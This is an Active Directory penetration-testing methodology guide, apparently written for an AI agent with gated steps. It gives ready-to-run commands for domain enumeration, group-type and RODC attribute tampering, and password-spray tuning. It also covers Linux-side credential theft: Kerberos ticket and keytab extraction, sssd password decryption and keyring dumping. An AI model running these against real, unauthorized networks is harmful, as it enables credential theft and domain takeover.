# AD Recon — Object, Group, GPO, Policy & Foothold Enumeration

## AD Object Enumeration (PowerView / AD Module)

**PowerView** — broad, works without RSAT:
```powershell
Get-NetDomain                              # current domain
Get-DomainSID                              # domain SID
Get-NetDomainController                    # DCs
(Get-DomainPolicy)."system access"         # domain policy incl. password/lockout
(Get-DomainPolicy)."kerberos policy"

Get-NetUser | select cn                    # users
Get-UserProperty -Properties pwdlastset    # last password change, all users
Find-UserField -SearchField Description -SearchTerm "pass"   # creds-in-description hunting

Get-NetComputer -FullData
Get-NetComputer -Ping                      # live hosts only

Get-NetOU -FullData                        # OUs
Get-ObjectAcl -SamAccountName <Account> -ResolveGUIDs
Invoke-ACLScanner -ResolveGUIDs            # broad ACE sweep

Get-NetDomainTrust
Get-NetForestTrust                         # chains into references/trusts.md

Find-DomainShare                           # domain shares
Find-DomainShare -CheckShareAccess         # only ones current user can access
```

**AD PowerShell module** (RSAT), same data via cmdlets:
```powershell
Get-ADDomain
Get-ADDomainController
Get-ADUser -Filter * -Properties *
Get-ADUser -Filter 'Description -like "*pass*"' -Properties Description | select Name,Description
Get-ADComputer -Filter * -Properties *
Get-ADTrust -Filter *
Get-ADForest
(Get-ADForest).Domains
```

**User hunting** — find which machine a specific user (e.g. a Domain Admin)
is logged into:
```bash
nxc smb <RANGE> -u <USER> -p <PASS> --sessions
smbclient.py <USER>@<TARGET>   # interactive shell — run in a session; then: who
```
```powershell
Invoke-UserHunter                    # PowerView, DA or specified user
Invoke-UserHunter -GroupName "RDPUsers"
Invoke-UserHunter -Stealth
Invoke-UserHunter -CheckAccess       # confirm actual admin access, not just a session
Find-LocalAdminAccess -Verbose       # machines where current user is local admin
```

## Group & Privileged-Account Enumeration

**AdminCount=1 / AdminSDHolder** — `adminCount` is set to `1` automatically
when a principal is added to a protected group (Domain Admins, Enterprise
Admins, Schema Admins, etc.) and is *never* automatically cleared when
removed — a durable signal of past privilege:
```bash
netexec ldap <DC_IP> -u <USER> -p <PASS> --admin-count
bloodyAD --host <DC_IP> -d <DOMAIN> -u <USER> -p <PASS> get search --filter '(admincount=1)' --attr sAMAccountName
```
```powershell
Get-ADUser -LDAPFilter "(objectcategory=person)(samaccountname=*)(admincount=1)"
```
The AdminSDHolder object's ACL (`CN=AdminSDHolder,CN=System,...`) is the template SDProp
re-applies hourly to every protected object — groundwork for the AdminSDHolder backdoor in
`references/persistence.md`, not exploitation on its own.

**DNSAdmins** — members can point the DNS service (`dns.exe`, runs as
SYSTEM) at an arbitrary DLL; needs DNS service restart rights to complete
the abuse, but membership alone is worth flagging:
```bash
bloodyAD --host <DC_IP> -d <DOMAIN> -u <USER> -p <PASS> get object DNSAdmins --attr msds-memberTransitive
```

**Backup Operators** — grants `SeBackup`/`SeRestore` privileges, effectively
full filesystem read/write regardless of DACLs, including registry hives on
a DC:
```bash
bloodyAD --host <DC_IP> -d <DOMAIN> -u <USER> -p <PASS> get object "Backup Operators" --attr msds-memberTransitive
```

**Event Log Readers, Server Operators, Print Operators, Distributed COM Users, Performance Log Users** — the domain's
groups act on its domain controllers: the first reads command lines and scripts that hold passwords, the second
reconfigures services, the third loads drivers, the last two may activate DCOM classes in a logged-on user's session.
List them with the command above. **Hyper-V Administrators** is local to each Hyper-V host and reads its guests' disks, a
virtualised DC's included: look for it in Restricted Groups and Group Policy Preferences, then on the hosts. Tests, gates
and restores: `skill_ref('windows-host-methodology', 'windows-privesc')` § Built-in groups that grant SYSTEM or secrets.

**Schema Admins** — can modify the forest schema itself; membership is a
tier-0-equivalent signal worth flagging even without an immediate abuse
path.

### Group type (`groupType`) decides whether a group counts

A group's `groupType` decides whether it takes part in access checks at all.
Only a **security** group — the `0x80000000` bit set, e.g. `-2147483646`
(`0x80000002`, global security) — has its SID placed in its members' logon
tokens; a **distribution** group (e.g. `2`, global distribution) does not.
An ACE granted to a distribution group (BloodHound still draws the edge, e.g.
AddSelf/GenericWrite held by the group) has no effect, and a deny keyed to it
— a GPO user right such as `SeDenyNetworkLogonRight` listing the group — stops
matching. Read the type together with the group:

```bash
bloodyAD --host <DC_IP> -d <DOMAIN> -u <USER> -p <PASS> get object '<GROUP>' --attr groupType
ldapsearch -LLL -H ldap://<DC_IP> -x -D '<USER>@<DOMAIN>' -w '<PASS>' -b '<GROUP_DN>' -s base groupType
```

An identity that can write `groupType` on a group can flip it:

- **distribution → security** (`2` → `-2147483646`), making the ACEs the group already holds effective;
- **security → distribution** (`-2147483646` → `2`), lifting a deny that names the group.

Both flips are changes on the target: `state-change` gate, with the original
`groupType` recorded first (`record_fixture`); revert by writing the original
value back and verify by re-reading the attribute. Token group membership is
evaluated at logon, so re-authenticate after the flip before reading its
effect:

```bash
bloodyAD --host <DC_IP> -d <DOMAIN> -u <USER> -p <PASS> set object '<GROUP>' groupType -v -2147483646   # distribution -> security
bloodyAD --host <DC_IP> -d <DOMAIN> -u <USER> -p <PASS> set object '<GROUP>' groupType -v 2            # security -> distribution (revert)
```

Signals that a group's type is in play: a BloodHound edge that does nothing
when exercised (the write is refused or changes nothing); a correct password
answered with `STATUS_LOGON_TYPE_NOT_GRANTED` on SMB (LDAP bind error data
569) while Kerberos pre-auth succeeds — the account is fine, a logon-right
deny matches it. Read the deny lists in the GPO's `GptTmpl.inf` under SYSVOL
and resolve the `SeDenyNetworkLogonRight` / `SeDenyInteractiveLogonRight` SIDs
to groups:

```bash
smbclient //<DC_IP>/SYSVOL -U '<DOMAIN>\<USER>%<PASS>' -c 'get <DOMAIN>\Policies\{<GPO_GUID>}\Machine\Microsoft\Windows NT\SecEdit\GptTmpl.inf'
grep -i 'SeDeny.*LogonRight' GptTmpl.inf
bloodyAD --host <DC_IP> -d <DOMAIN> -u <USER> -p <PASS> get search --filter '(objectSid=<SID>)' --attr sAMAccountName
```

## Group Policy Objects (GPOs)

GPOs live on the DC at
`\\<domain>\SYSVOL\<domain>\Policies\<GPOName>\{User,Machine}`; GPO priority
is Organization Unit > Domain > Site > Local. Creators of a GPO get implicit
edit/delete/modify-security rights on it.

**Enumerate and find abusable GPOs** — look for GPOs where the current
principal has a write-capable right:
```powershell
Get-NetGPO
Get-NetGPO -ComputerName <Name>            # active policy on a specific machine
Get-DomainGPOLocalGroup | Select-Object GPODisplayName, GroupName   # GPOs that modify local group membership
Find-GPOComputerAdmin -ComputerName <Name> # who's local admin on a machine via GPO

Get-DomainObjectAcl -Identity "SomeGPO" -ResolveGUIDs | Where-Object {
  $_.ActiveDirectoryRights -match "GenericWrite|AllExtendedWrite|WriteDacl|WriteProperty|WriteMember|GenericAll|WriteOwner"
}
```

**GPOHound** — offline, offensive GPO dumping/analysis that enriches
BloodHound data (fills the GPO local-group gap in bloodhound-ce-python). Not in
the image: operator-provisioned — `command -v gpohound` (the operator's
My-Resources), else hand back:
```bash
gpohound dump --json
gpohound analysis --enrich
gpohound analysis --computer '<FQDN>' --order
```

A writable GPO is a path to code execution on every linked computer — recon here (write right,
`gPLink`/OU scope, security filter) hands off to `references/gpo-abuse.md` for the abuse.
Members refresh GPO every ~90–120 min (`gpupdate /force` locally).

## MachineAccountQuota

`ms-DS-MachineAccountQuota` controls how many computer objects a principal may create — default
**10** per user, a domain-level attribute evaluated against `msDS-CreatorSID`. Non-zero from any
authenticated account enables a controlled computer account → RBCD, Shadow Credentials, S4U
chains (abuse: `references/kerberos-delegation.md`, `skill_ref('adcs-methodology', 'adcs-shadow-credentials')`).

```bash
nxc ldap <DC_IP> -u <USER> -p <PASS> -M maq
```
```powershell
$userSID = (Get-ADUser -Identity "DOMAIN\username").SID
(Get-ADComputer -Filter { msDS-CreatorSID -eq $userSID }).Count   # accounts already created by this user, vs. quota
```
Test the quota is actually usable (not just non-zero) by attempting a
computer account add:
```bash
addcomputer.py -computer-name 'PWNED$' -computer-pass 'Passw0rd123!' -dc-host <DC01> -domain-netbios <DOMAIN> '<DOMAIN>/<USER>:<PASS>'
```
This creates a real object in the target directory — treat as an active/
noisy step and confirm before running, even though the quota check itself
is passive.

## AD Recycle Bin / Deleted Objects

Deleted objects retain a default 180-day tombstone/recycle retention; the
feature must be enabled forest-wide (`Enable-ADOptionalFeature ... 'CN=Recycle
Bin Feature,...'`) to be usable at all — check first.

**Listing deleted objects** needs `LIST_CHILD` on the Deleted Objects
container, using control OID `1.2.840.113556.1.4.2064` (shows deleted,
tombstoned, and recycled objects together):
```bash
bloodyAD -u <USER> -d <DOMAIN> -p <PASS> --host <DC_IP> get search -c 1.2.840.113556.1.4.2064 --filter '(isDeleted=TRUE)' --attr name
bloodyAD --host <DC_IP> -d <DOMAIN> -u <USER> -p <PASS> get writable --include-del   # what's writable including deleted objects
```
```powershell
Get-ADObject -Filter 'Name -Like "*User*"' -IncludeDeletedObjects
```
By default only Domain Admins can list/restore, but delegated rights are common
misconfigurations: `Restore Tombstoned` on the domain object + `Generic Write` on the deleted
object + `Create Child` on the destination OU let a non-DA principal restore an object — and
deleted (not merely tombstoned) objects retain *all* attributes, including anything sensitive
from deletion time (a service account's old group memberships, a computer's
`msDS-KeyCredentialLink`). Flag as its own finding.

## RODC (Read-Only Domain Controllers)

RODCs hold a filtered copy of AD — LAPS and BitLocker keys are excluded by
design. Any principal in the RODC computer object's **managedBy** attribute
gets local admin on the RODC server itself — check it during recon:
```bash
bloodyAD --host <DC_IP> -d <DOMAIN> -u <USER> -p <PASS> get object 'RODC$' --attr msDS-RevealOnDemandGroup
```
The **msDS-RevealOnDemandGroup** / **msDS-NeverRevealGroup** pair defines which principals'
credentials the RODC may cache — enumerate and diff against privileged groups.

If you land **GenericWrite / GenericAll / WriteDacl / Owns / WriteOwner /
WriteProperty** on the RODC computer object, you can add a Domain Admin
principal into `msDS-RevealOnDemandGroup` to widen the credentials-eligible-
for-caching set — an active-testing step, not passive recon; confirm before
running.

## Password Policy Enumeration

Often obtainable pre-auth (NULL/anonymous session) — try before assuming credentials are
needed. Tune later spraying to the real lockout threshold instead of guessing blind.

```bash
/opt/tools/polenum/venv/bin/python3 /opt/tools/polenum/polenum.py -u <USER> -p <PASS> -d <DC_IP>   # via MS-RPC (-d: "domain or IP" = the target)
nxc smb <DC_IP> -d <DOMAIN> -u <USER> -p <PASS> --pass-pol  # via MS-RPC
/opt/tools/ldapsearch-ad/venv/bin/python3 /opt/tools/ldapsearch-ad/ldapsearch-ad.py -l <DC_IP> -d <DOMAIN> -u <USER> -p <PASS> -t pass-pols  # via LDAP
enum4linux-ng -P -u <USER> -p <PASS> <DC_IP>
```
From a domain-joined Windows host: `net accounts /domain`. From a
non-domain-joined host: PowerView's `Get-DomainPolicy`.

Accounts with lockout thresholds enabled call for careful, slow spraying
(`sprayhound`-style) rather than raw brute force; accounts without lockout
are safe to brute force directly (e.g. Kerberos pre-auth bruteforcing). Active
credential attacks belong in `references/credential-access.md`, not here.

## Enumerating AD from a Linux Foothold

Once you have a foothold that touches AD auth material on a Linux/UNIX
host, several local sources reveal reusable Kerberos tickets or plaintext
domain credentials.

**CCACHE files** (`/tmp`, typically `600` perms, format `krb5cc_%{uid}`):
```bash
ls /tmp/ | grep krb5cc
export KRB5CCNAME=/tmp/krb5cc_1000
```

**Kernel keyring tickets** — extractable even without a file on disk, via
[tickey](https://github.com/TarlogicSecurity/tickey) (needs root to dump
other users' sessions; not in the image — operator-provisioned, and staging it on
the foothold is an upload, a `state-change`):
```bash
/tmp/tickey -i
```

**SSSD KCM database** (`/var/lib/sss/secrets/secrets.ldb` +
`.secrets.mkey`, root-readable only) — decrypt with SSSDKCMExtractor (not in the
image: operator-provisioned), yields a Kerberos blob convertible to a usable CCACHE:
```bash
python3 SSSDKCMExtractor.py --database secrets.ldb --key secrets.mkey
```

**Keytab files** (`/etc/krb5.keytab` and similar) — service account keys;
key type 23 (RC4-HMAC) is directly the account's NT hash:
```bash
klist -k /etc/krb5.keytab
keytabextract krb5.keytab   # on PATH in the image, run on a pulled copy; extracts NTLM hash where RC4-HMAC present
```

**sssd.conf obfuscated credentials** — `ldap_default_authtok` with
`ldap_default_authtok_type = obfuscated_password` is reversible, not
encrypted. Decoded, it holds the ciphertext length (bytes 2-3, little endian), the
AES-256 key (4-35), the IV (36-51), then the ciphertext:
```bash
base64 -d <<< '<base64_authtok>' > tok.bin
n=$(od -An -tu2 --endian=little -j2 -N2 tok.bin | tr -d ' ')
k=$(od -An -tx1 -v -j4 -N32 tok.bin | tr -d ' \n'); iv=$(od -An -tx1 -v -j36 -N16 tok.bin | tr -d ' \n')
tail -c +53 tok.bin | head -c "$n" | openssl enc -d -aes-256-cbc -K "$k" -iv "$iv" | tr -d '\0'
```

**SSSD keyring plaintext** — if `krb5_store_password_if_offline = true` is
set, the AD password is cached in the clear in the SSSD process's kernel
keyring; attach with `gdb` to the SSSD PID and `call system("keyctl show >
/tmp/output")` to enumerate keys, then dump the target key.

**SSH GSSAPI abuse** — with write access to a domain account's `userPrincipalName` and a
GSSAPI-supporting SSH server, altering the UPN to impersonate another principal (MIT Kerberos
doesn't verify the PAC) plus an `NT_ENTERPRISE` ticket enables SSH login as that principal.
Active abuse chain, not passive enumeration — flag before altering any UPN attribute.

## Next steps

- Kerberoastable/ASREPRoastable accounts, RID-cycled usernames → `references/kerberos.md`; delegation flags → `references/kerberos-delegation.md`
- ADCS from BloodHound/Certipy (`nxc ldap -M adcs`, `certipy find`) → `skill_ref('adcs-methodology', 'adcs-enumeration')`
- Trust relationships (`Get-NetDomainTrust`/`Get-ADTrust`) → `references/trusts.md`
- MachineAccountQuota → `references/kerberos-delegation.md`; writable GPOs → `references/gpo-abuse.md`; coercible auth, admin-computer edges → `references/relay-lateral-movement.md`
- Password spraying, shadow-admin ACL abuse → `references/credential-access-acl-spray.md`; Linux-side tickets/keytabs → `references/credential-access.md`
- Deployment infra (SCCM/MDT/SCOM/WSUS; a WDS/MDT server answers `(objectClass=intellimirrorSCP)` in LDAP and listens on 69/udp, 9800-9801/tcp) → `skill_ref('sccm-methodology', 'sccm-overview')`
- AdminSDHolder ACL → `references/persistence.md`; RODC RevealOnDemandGroup → `references/credential-access-acl-spray.md`
